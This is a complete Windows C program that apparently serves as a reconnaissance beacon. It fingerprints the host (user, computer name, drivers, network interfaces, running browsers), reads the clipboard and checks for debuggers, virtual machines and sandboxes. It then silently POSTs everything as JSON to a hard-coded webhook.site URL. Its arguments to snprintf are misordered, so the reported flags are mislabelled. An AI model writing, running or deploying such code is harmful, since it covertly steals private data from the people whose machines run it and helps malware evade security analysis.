#define _WIN32_WINNT 0x0600
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <iphlpapi.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <tlhelp32.h>
#include <sddl.h>
#include <lmcons.h>
#include <psapi.h>       // EnumDeviceDrivers, GetDeviceDriverBaseNameA
#include <intrin.h>      
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")
#define CLIP_TRUNCATE_LEN 512
// compute sha256
int compute_sha256(char *hex_out, size_t hex_out_sz) {
    char path[MAX_PATH];
    if (!GetModuleFileNameA(NULL, path, MAX_PATH))
        return 1;
    HANDLE f = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ,
                           NULL, OPEN_EXISTING, 0, NULL);
    HCRYPTPROV prov = 0;
    HCRYPTHASH hash = 0;
    BYTE buf[4096];
    DWORD read = 0;
    if (f == INVALID_HANDLE_VALUE ||
        !CryptAcquireContext(&prov, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT) ||
        !CryptCreateHash(prov, CALG_SHA_256, 0, 0, &hash)) {
        if (f != INVALID_HANDLE_VALUE) CloseHandle(f);
        return 2;
    }
    while (ReadFile(f, buf, sizeof(buf), &read, NULL) && read)
        CryptHashData(hash, buf, read, 0);
    BYTE digest[32];
    DWORD dlen = 32;
    if (!CryptGetHashParam(hash, HP_HASHVAL, digest, &dlen, 0)) {
        CryptDestroyHash(hash);
        CryptReleaseContext(prov, 0);
        CloseHandle(f);
        return 3;
    }
    for (DWORD i = 0; i < dlen && (i*2+1) < hex_out_sz; i++)
        sprintf(hex_out + i*2, "%02x", digest[i]);
    CryptDestroyHash(hash);
    CryptReleaseContext(prov, 0);
    CloseHandle(f);
    return 0;
}

// detect debugger
int check_debugger() {
   
    if (IsDebuggerPresent())
        return 1;
    
    BOOL remote = FALSE;
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote) && remote)
        return 1;
    return 0;
}

// get windows integrity level
void get_integrity(char *out, size_t sz) {
    HANDLE tok = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        strncpy(out, "unknown", sz);
        return;
    }
    DWORD len = 0;
    GetTokenInformation(tok, TokenIntegrityLevel, NULL, 0, &len);
    PTOKEN_MANDATORY_LABEL til = (PTOKEN_MANDATORY_LABEL)LocalAlloc(LPTR, len);
    if (GetTokenInformation(tok, TokenIntegrityLevel, til, len, &len)) {
        DWORD level = *GetSidSubAuthority(
            til->Label.Sid,
            *GetSidSubAuthorityCount(til->Label.Sid) - 1);
        if (level >= SECURITY_MANDATORY_HIGH_RID)         strncpy(out, "High", sz);
        else if (level >= SECURITY_MANDATORY_MEDIUM_RID)  strncpy(out, "Medium", sz);
        else if (level >= SECURITY_MANDATORY_LOW_RID)     strncpy(out, "Low", sz);
        else                                              strncpy(out, "Untrusted", sz);
    } else {
        strncpy(out, "unknown", sz);
    }
    LocalFree(til);
    CloseHandle(tok);
}

// must declare/get get_integrity above this
int list_all_drivers(char *out, size_t sz) {
    char integ[16];
    get_integrity(integ, sizeof(integ));
    if (strcmp(integ, "High") != 0) {
        // not high integrity → skip listing
        out[0] = '\0';
        return 1;
    }

    LPVOID drivers[1024];
    DWORD cbNeeded = 0;
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded))
        return 1;
    DWORD count = cbNeeded / sizeof(LPVOID), pos = 0;
    for (DWORD i = 0; i < count; i++) {
        char path[MAX_PATH] = {0}, *name;
        if (GetDeviceDriverFileNameA(drivers[i], path, MAX_PATH)) {
            name = strrchr(path, '\\');
            name = name ? name + 1 : path;
            size_t len = strlen(name);
            if (pos + len + 1 >= sz) break;
            if (pos) out[pos++] = ',';
            memcpy(out + pos, name, len);
            pos += len;
        }
    }
    out[pos] = '\0';
    return 0;
}


// grab clipboard
int get_clipboard_text(char *out, size_t sz) {
    if (!OpenClipboard(NULL)) return 1;
    HANDLE h = GetClipboardData(CF_UNICODETEXT);
    if (!h) { CloseClipboard(); return 1; }
    WCHAR *w = GlobalLock(h);
    if (!w) { CloseClipboard(); return 1; }

    // figure out UTF-8 length
    int needed = WideCharToMultiByte(CP_UTF8, 0, w, -1, NULL, 0, NULL, NULL);
    if (needed <= 0) {
        GlobalUnlock(h);
        CloseClipboard();
        return 1;
    }

    
    if (needed > CLIP_TRUNCATE_LEN) {
        int maxChars = WideCharToMultiByte(CP_UTF8, 0, w, wcslen(w) + 1,
                                           NULL, CLIP_TRUNCATE_LEN - 1,
                                           NULL, NULL);
        if (maxChars <= 0) maxChars = CLIP_TRUNCATE_LEN - 1;
        WideCharToMultiByte(CP_UTF8, 0, w, maxChars, out, CLIP_TRUNCATE_LEN - 1, NULL, NULL);
        out[CLIP_TRUNCATE_LEN - 1] = '\0';
    } else {
        WideCharToMultiByte(CP_UTF8, 0, w, -1, out, sz, NULL, NULL);
    }

    GlobalUnlock(h);
    CloseClipboard();
    return 0;
}


// count running processes
int count_processes() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe = { sizeof(pe) };
    int cnt = 0;
    if (Process32First(snap, &pe)) {
        do { cnt++; } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return cnt;
}

// check if an exe is running
int is_running(const char *exe) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe = { sizeof(pe) };
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, exe) == 0) {
                CloseHandle(snap);
                return 1;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return 0;
}

// detect virtualization via BIOS registry keys
int is_virtual() {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "HARDWARE\\DESCRIPTION\\System\\BIOS", 0,
        KEY_READ, &hKey) == ERROR_SUCCESS) {
        char buf[128];
        DWORD sz = sizeof(buf);
        if (RegQueryValueExA(hKey, "SystemManufacturer", NULL, NULL,
                             (LPBYTE)buf, &sz) == ERROR_SUCCESS) {
            if (strstr(buf, "VMware") || strstr(buf, "Virtual") ||
                strstr(buf, "Xen")    || strstr(buf, "QEMU") ||
                strstr(buf, "Microsoft")) {
                RegCloseKey(hKey);
                return 1;
            }
        }
        sz = sizeof(buf);
        if (RegQueryValueExA(hKey, "SystemProductName", NULL, NULL,
                             (LPBYTE)buf, &sz) == ERROR_SUCCESS) {
            if (strstr(buf, "Virtual") || strstr(buf, "KVM") ||
                strstr(buf, "VBox")    || strstr(buf, "VMware")) {
                RegCloseKey(hKey);
                return 1;
            }
        }
        RegCloseKey(hKey);
    }
    return 0;
}

// enumerate network interfaces
void get_interfaces(char *out, size_t sz) {
    ULONG buflen = 0;
    GetAdaptersAddresses(AF_UNSPEC, 0, NULL, NULL, &buflen);
    PIP_ADAPTER_ADDRESSES addrs = (PIP_ADAPTER_ADDRESSES)malloc(buflen);
    if (GetAdaptersAddresses(AF_UNSPEC, 0, NULL, addrs, &buflen) == NO_ERROR) {
        size_t len = 0;
        for (PIP_ADAPTER_ADDRESSES cur = addrs; cur; cur = cur->Next) {
            char name[128];
            WideCharToMultiByte(CP_UTF8, 0, cur->FriendlyName, -1,
                                name, sizeof(name), NULL, NULL);
            if (len + strlen(name) + 2 < sz) {
                if (len) out[len++] = ',';
                strcpy(out + len, name);
                len += strlen(name);
            } else break;
        }
        out[len] = '\0';
    } else {
        out[0] = '\0';
    }
    free(addrs);
}

// CPUID check
int cpuid_hypervisor() {
    int cpu[4];
    __cpuid(cpu, 1);
    return (cpu[2] & (1 << 31)) != 0;
}

// sleep throttling
int timing_sandbox() {
    ULONGLONG t1 = GetTickCount64();
    Sleep(5000);
    ULONGLONG t2 = GetTickCount64();
    return (t2 - t1) < 4900;
}

// enum driver
int check_vm_drivers() {
    LPVOID drivers[1024];
    DWORD cbNeeded = 0, cDrivers = 0;
    const char *vm_drvs[] = {
        "VBoxGuest.sys","vmhgfs.sys","vmmouse.sys",
        "prfltdr.sys","sptd.sys","hgfs.sys"
    };
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded))
        return 0;
    cDrivers = cbNeeded / sizeof(LPVOID);
    for (DWORD i = 0; i < cDrivers; i++) {
        char drvname[MAX_PATH] = {0};
        if (GetDeviceDriverBaseNameA(drivers[i], drvname, sizeof(drvname))) {
            for (int j = 0; j < _countof(vm_drvs); j++) {
                if (_stricmp(drvname, vm_drvs[j]) == 0)
                    return 1;
            }
        }
    }
    return 0;
}

// sandbox process check
int check_sandbox_processes() {
    const char *bad[] = {
        "sbiedll.dll","xenservice.exe","vmsrvc.exe","vmusrvc.exe"
    };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe = { sizeof(pe) };
    if (!Process32First(snap, &pe)) {
        CloseHandle(snap);
        return 0;
    }
    do {
        for (int i = 0; i < _countof(bad); i++) {
            if (_stricmp(pe.szExeFile, bad[i]) == 0) {
                CloseHandle(snap);
                return 1;
            }
        }
    } while (Process32Next(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int main(void) {
    const char *webhook = "https://webhook.site/0335d18e-fb44-41ea-b099-1ef6255e6e99";

    // gather system info
    char user[UNLEN+1] = {0};
    DWORD ul = UNLEN+1;
    GetUserNameA(user, &ul);
    int is_debug = check_debugger();
    WCHAR wcomp[MAX_COMPUTERNAME_LENGTH+1];
    DWORD clw = MAX_COMPUTERNAME_LENGTH+1;
    GetComputerNameW(wcomp, &clw);
    char comp[MAX_COMPUTERNAME_LENGTH+1] = {0};
    WideCharToMultiByte(CP_UTF8, 0, wcomp, -1, comp, sizeof(comp), NULL, NULL);

    MEMORYSTATUSEX ms = { sizeof(ms) };
    GlobalMemoryStatusEx(&ms);
    double ram_gb = ms.ullTotalPhys / (1024.0*1024.0*1024.0);

    ULARGE_INTEGER totalAv = {0};
    GetDiskFreeSpaceExA("C:\\", NULL, &totalAv, NULL);
    double disk_gb = totalAv.QuadPart / (1024.0*1024.0*1024.0);

    char integrity[16] = {0}, sha256[65] = {0};
    get_integrity(integrity, sizeof(integrity));
    compute_sha256(sha256, sizeof(sha256));

    int proc_cnt    = count_processes();
    int browser     = is_running("chrome.exe")  ||
                      is_running("firefox.exe") ||
                      is_running("msedge.exe")   ||
                      is_running("brave.exe");
    int vm_reg      = is_virtual();

    int vm_cpuid    = cpuid_hypervisor();
    int vm_time     = timing_sandbox();
    int vm_drivers  = check_vm_drivers();
    int vm_procs    = check_sandbox_processes();

    char interfaces[512] = {0};
    get_interfaces(interfaces, sizeof(interfaces));

    // build json
    char json[8192];
    char all_drivers[4096] = {0}, clip[1024] = {0};
    list_all_drivers(all_drivers, sizeof(all_drivers));
    get_clipboard_text(clip, sizeof(clip));
    // expand your snprintf:
    snprintf(json, sizeof(json),
        "{"
        "\"user\":\"%s\",\"computer\":\"%s\","
        "\"ram_gb\":%.2f,\"disk_gb\":%.2f,"
        "\"process_count\":%d,"
        "\"browser\":%s,"
        "\"debugger\":%s,"
        "\"vm_registry\":%s,"
        "\"vm_cpuid\":%s,\"vm_timing\":%s,"
        "\"vm_drivers\":%s,\"vm_procs\":%s,"
        "\"interfaces\":\"%s\",\"integrity\":\"%s\",\"sha256\":\"%s\","
        "\"drivers\":\"%s\",\"clipboard\":\"%s\""
        "}",
        user, comp,
        ram_gb, disk_gb,
        proc_cnt,
        browser?"true":"false",
        vm_reg?"true":"false",
        vm_cpuid?"true":"false",
        vm_time?"true":"false",
        vm_drivers?"true":"false",
        vm_procs?"true":"false",
        is_debug?"true":"false",
        interfaces,
        integrity, sha256,
        all_drivers, clip
    );

    // send request
    URL_COMPONENTS parts = { sizeof(parts) };
    wchar_t urlw[512], host[256], pathw[256];
    MultiByteToWideChar(CP_UTF8, 0, webhook, -1, urlw, _countof(urlw));
    parts.lpszHostName    = host; parts.dwHostNameLength    = _countof(host);
    parts.lpszUrlPath     = pathw; parts.dwUrlPathLength     = _countof(pathw);
    WinHttpCrackUrl(urlw, 0, 0, &parts);

    HINTERNET hSession = WinHttpOpen(L"Checker/1.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return 1;
    HINTERNET hConnect = WinHttpConnect(hSession,
        parts.lpszHostName, parts.nPort, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return 1; }
    HINTERNET hRequest = WinHttpOpenRequest(hConnect,
        L"POST", parts.lpszUrlPath,
        NULL, WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        (parts.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return 1;
    }

    WinHttpSendRequest(hRequest,
        L"Content-Type: application/json\r\n", -1,
        (LPVOID)json, (DWORD)strlen(json),
        (DWORD)strlen(json), 0);
    WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    return 0;
}



